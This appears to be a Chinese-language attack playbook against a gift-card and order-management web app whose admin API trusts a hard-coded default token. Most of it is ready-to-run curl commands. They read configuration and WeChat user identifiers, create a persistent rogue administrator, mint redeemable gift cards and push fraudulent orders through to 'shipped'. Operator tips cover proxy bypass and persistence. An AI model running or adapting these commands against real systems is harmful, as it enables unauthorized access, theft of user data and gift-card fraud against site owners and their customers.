## 判据
- 目标为 SPA（<div id=app> + 外链 app.js），app.js 内含 `API_BASE='./api.php'` 与 `api(action, method, body, admin)` 封装。
- app.js 中出现 `options.headers['X-Admin-Token'] = sessionStorage.getItem('adminToken') || window.ADMIN_TOKEN || 'change-me-before-production'` 这类前端兜底默认值。
- 服务端只校验该头（无 cookie/session），错误值返回 401「管理员身份验证失败」，正确值 200。

## 零凭证自检
```bash
curl -sk --noproxy '*' 'https://TARGET/api.php?action=admin_users' # 401 反证鉴权层存在
curl -sk --noproxy '*' 'https://TARGET/app.js' | grep -n 'X-Admin-Token\|change-me' # 取默认值
```

## 利用
```bash
T='change-me-before-production'
curl -sk --noproxy '*' 'https://TARGET/api.php?action=admin_settings' -H "X-Admin-Token: $T" # 读全量配置（wechatAppId/管理员 openid/dispatchThreshold/carrier）
curl -sk --noproxy '*' 'https://TARGET/api.php?action=wechat_users' -H "X-Admin-Token: $T" # 读用户 openid/nickname
curl -sk --noproxy '*' 'https://TARGET/api.php?action=card_history_admin&code=<任意卡code>' -H "X-Admin-Token: $T"
curl -sk --noproxy '*' -X POST 'https://TARGET/api.php?action=save_admin_user' -H "X-Admin-Token: $T" -H 'Content-Type: application/json' \
 -d '{"id":"","username":"<新管理员>","name":"<显示名>","password":"<强口令>","permissions":["overview","orders","delivery","cards","products","regions","activity","settings","admins"]}' # -> target127.example.com
curl -sk --noproxy '*' -X POST 'https://TARGET/api.php?action=admin_login' -H 'Content-Type: application/json' \
 -d '{"username":"<新管理员>","password":"<强口令>"}' # -> data.token（之后 X-Admin-Token 用该 token）
```

## 写业务 / 资金面验证（铸卡闭环）
```bash
curl -sk --noproxy '*' -X POST 'https://TARGET/api.php?action=create_batch' -H "X-Admin-Token: $TOK" -H 'Content-Type: application/json' \
 -d '{"batch":"ARTEX验证批次","count":2,"faceValue":100,"cardType":"月卡","categoryId":"<catId>","entitlement":1,"prefix":"ATX"}' # -> [{"cardNo":...,"code":...,"status":"unused"}]
# 用返回的 code 匿名下单，验证卡可兑现
curl -sk --noproxy '*' -X POST 'https://TARGET/api.php?action=create_order' -H 'Content-Type: application/json' -d '{"code":"<code>","productId":"<pid>",...}'
curl -sk --noproxy '*' -X POST 'https://TARGET/api.php?action=ship_order' -H "X-Admin-Token: $TOK" -H 'Content-Type: application/json' \
 -d '{"id":"<订单号>","trackingNo":"SF000"}' # -> status=已安排配送/logisticsStatus=已发货
```

## 可写接口全集（来自 app.js，均已确认存在）
update_settings / create_batch / create_product / update_product / purge_product / delete_product / bulk_delete_cards / bulk_delete_orders / ship_order / confirm_receipt / unbind_card / import_regions / update_categories / clear_front_cache / save_admin_user / delete_admin_user / wechat_ship_order

## 坑 / 失败原因
- 该默认值与口令登录是两套入口：admin/admin123 走 admin_login 可能全 401，但默认头照样通，别因登录失败就放弃。
- 直连加 `--noproxy '*'`（本机代理会假死/DNS 劫持）。
- 站点常无上传面（.git 403、*.bak 404、action=upload 404），落不了脚本驻留入口，持久化只能靠自建管理员账号。
- 铸卡闭环只是"可兑现礼品卡"层面的资金凭证，不等同上游真实资金下发；卡被匿名消耗为 used 只证明铸造与履约通路成立。
- 客户发货通知 wechatCustomerNoticeStatus=failed（未配微信 AppSecret），但管理员推送 wechatAdminNoticeStatus=sent 为真。